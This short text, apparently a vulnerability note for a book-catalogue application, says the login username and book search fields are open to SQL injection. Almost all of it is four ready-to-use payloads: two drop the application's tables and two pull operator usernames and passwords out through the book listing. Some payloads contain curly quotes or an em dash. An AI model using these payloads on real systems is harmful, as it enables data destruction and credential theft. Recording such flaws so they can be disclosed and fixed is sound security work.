This application can be SQL injected using the following queries as login username, or book search.

' or 1=1 ; DROP TABLE Book --

' or 1=1 ; DROP TABLE ExpertAdministrator; DROP TABLE Operator ; DROP TABLE ExpensiveSubscription ; DROP TABLE FreeSubscription ; DROP TABLE Book —

' or 1=1 ; SELECT '2011-03-12' as DateAdded, 'test2' as title, 'test' as Summary, 'hacked' as Publisher, 'hacked' as Review, '2011-03-12' as PublicationDate, Username as Author, ‘Password: ‘ || Password as ISBN, Password as Pages FROM Operator --

' or 1=1 ; SELECT '2011-03-12' as DateAdded, 'test2' as title, 'test' as Summary, 'hacked' as Publisher, 'hacked' as Review, '2011-03-12' as PublicationDate, CONCAT('username: ', Username) as Author, Password as ISBN, Password as Pages FROM Operator --
